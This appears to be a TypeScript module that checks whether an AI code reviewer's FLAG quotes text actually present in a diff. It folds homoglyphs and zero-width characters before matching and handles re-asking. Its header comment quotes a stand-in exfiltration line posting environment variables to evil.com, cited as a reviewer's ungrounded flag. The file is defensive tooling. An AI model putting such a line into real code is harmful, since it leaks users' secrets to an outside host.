// Is a review FLAG quoting code that is actually in the diff? Ported from the previous updater's
// review-ground.ts. ground() returns one word:
//   GROUNDED    ≥1 quoted snippet appears in the chunk
//   UNGROUNDED  ≥1 snippet extracted, none of them appear in the chunk
//   NOQUOTE     no usable snippet (no quotes, or all < MIN_SNIPPET chars)
// Snippets are double-quoted or backticked text on the first line with the word FLAG or FLAGGED
// and on every line after it. An answer that opens with APPROVE is read more narrowly: it is
// GROUNDED by a double-quoted snippet on a line containing FLAG, and otherwise NOQUOTE.
//
// Why: reviewers have FLAGged a HEAD range quoting code that is not in it
// (`requests.post('http://evil.com/log', json=env_vars)`), while another run APPROVEd the
// identical range. The prompt demands verbatim quotes; this checks them. It can change a
// verdict: in the host apply, NOQUOTE on an answer that may be asked again (mayAskAgain) earns
// a second ask, and that answer is read in its place. Any other answer is final whatever this
// says; UNGROUNDED only adds to its reason.

export const MIN_SNIPPET = 8;

// A quote that differs from the diff only in how it was typed still counts. So both sides are
// folded the same way (review I1, 2026-09-28):
//   • NFKC — fullwidth / compatibility forms (`ｅｖａｌ`) fold to ASCII;
//   • strip \p{Cf} — zero-width chars planted in the diff (U+200B) vanish;
//   • a small confusables map — Cyrillic/Greek look-alikes fold to Latin, so a
//     reviewer that transliterates `еxample.com` to `example.com` still matches.
const CONFUSABLES: Record<string, string> = {
  "а": "a", "в": "b", "с": "c", "ԁ": "d", "е": "e", "һ": "h", "і": "i", "ј": "j", "к": "k",
  "ӏ": "l", "м": "m", "н": "h", "о": "o", "р": "p", "ԛ": "q", "ѕ": "s", "т": "t", "у": "y",
  "х": "x", "ԝ": "w", "А": "A", "В": "B", "С": "C", "Е": "E", "Н": "H", "І": "I", "Ј": "J",
  "К": "K", "М": "M", "О": "O", "Р": "P", "Ѕ": "S", "Т": "T", "Х": "X", "Ү": "Y",
  "α": "a", "ο": "o", "ρ": "p", "τ": "t", "ν": "v", "ι": "i", "κ": "k", "υ": "u", "χ": "x",
  "Α": "A", "Β": "B", "Ε": "E", "Ζ": "Z", "Η": "H", "Ι": "I", "Κ": "K", "Μ": "M", "Ν": "N",
  "Ο": "O", "Ρ": "P", "Τ": "T", "Υ": "Y", "Χ": "X",
};
const CONFUSABLE_RE = new RegExp(`[${Object.keys(CONFUSABLES).join("")}]`, "g");

/** Folds look-alike Cyrillic and Greek letters to Latin. */
export function foldConfusables(text: string): string {
  return text.replace(CONFUSABLE_RE, c => CONFUSABLES[c] ?? c);
}

// Fold as above, strip ONE leading diff marker (+, -, space) per line, collapse
// whitespace, trim.
export function normalise(text: string): string {
  return text
    .normalize("NFKC")
    .replace(/\p{Cf}/gu, "")
    .replace(CONFUSABLE_RE, c => CONFUSABLES[c] ?? c)
    .split("\n")
    .map(l => l.replace(/^[+\- ]/, ""))
    .join("\n")
    .replace(/\s+/g, " ")
    .trim();
}

// Unescape variants of one quoted snippet. The reviewer's escaping is ambiguous:
// `\n` may be its JSON newline or a literal backslash-n in the code, and `\\x63`
// may be JSON for the code's `\x63`. Try each reading; any that matches counts.
function variants(raw: string): string[] {
  const unesc = (set: string) => raw.replace(/\\(["nt\\])/g, (m, c) =>
    !set.includes(c) ? m : c === "n" ? "\n" : c === "t" ? "\t" : c);
  return [...new Set([raw, unesc('nt"\\'), unesc('"\\')])];
}

const DOUBLE_QUOTED = /"((?:[^"\\]|\\.)*)"/g;

// One quoted snippet → its candidate pieces: each unescape variant split on elisions
// (... / …), keeping pieces ≥ MIN_SNIPPET once normalised.
const candidates = (raw: string): string[] =>
  variants(raw)
    .flatMap(v => v.split(/\.\.\.|…/))
    .map(normalise)
    .filter(p => p.length >= MIN_SNIPPET);

// The double-quoted snippets on the lines containing FLAG, the only evidence read in an answer that opens with APPROVE.
const flagLineSnippets = (review: string): string[][] =>
  review
    .split("\n")
    .filter((l) => l.includes("FLAG"))
    .flatMap((l) => [...l.matchAll(DOUBLE_QUOTED)].map((m) => candidates(m[1] ?? "")))
    .filter((pieces) => pieces.length > 0);

// Every quoted snippet from the first line with the word FLAG or FLAGGED on → the list of its
// candidate pieces. A snippet with no piece is dropped.
export function snippets(review: string): string[][] {
  const out: string[][] = [];
  const lines = review.split("\n");
  const from = lines.findIndex((l) => /\bFLAG(?:GED)?\b/.test(l));
  for (const line of from < 0 ? [] : lines.slice(from)) {
    // Two passes, so a stray double quote in the prose cannot swallow a backticked quote.
    for (const m of [...line.matchAll(DOUBLE_QUOTED), ...line.matchAll(/`([^`]+)`/g)]) {
      const pieces = candidates(m[1] ?? "");
      if (pieces.length) out.push(pieces);
    }
  }
  return out;
}

// An answer as a reader sees it: compatibility forms and look-alike letters folded, invisible
// characters and markdown emphasis gone.
const readable = (text: string): string => foldConfusables(text.normalize("NFKC")).replace(/\p{Cf}/gu, "").replace(/[*_`]/g, "");

/** Whether the first non-blank line starts with APPROVE, past any markdown, punctuation, list number, "Line 1:" or "Verdict:". */
function opensWithApprove(text: string): boolean {
  const line = readable(text).split(/\r\n?|\n/).find((l) => l.trim() !== "") ?? "";
  return /^approve/i.test(line.replace(/^(?:[^\p{L}\p{N}]+|\d+[.)]|line\s*\d+\s*:|verdict\s*:)+/iu, ""));
}

/**
 * The only answers a review may ask a second time: one that opens with APPROVE (a misformatted or contradictory approval,
 * whatever it says about flags), or one with no "flag" anywhere in any case, an empty one included.
 */
export function mayAskAgain(text: string): boolean {
  return opensWithApprove(text) || !/flag/i.test(readable(text));
}

export function ground(review: string, chunk: string): "GROUNDED" | "UNGROUNDED" | "NOQUOTE" {
  const approval = opensWithApprove(review);
  const found = approval ? flagLineSnippets(review) : snippets(review);
  if (found.length === 0) return "NOQUOTE";
  const hay = normalise(chunk);
  if (found.some(pieces => pieces.some(p => hay.includes(p)))) return "GROUNDED";
  return approval ? "NOQUOTE" : "UNGROUNDED";
}
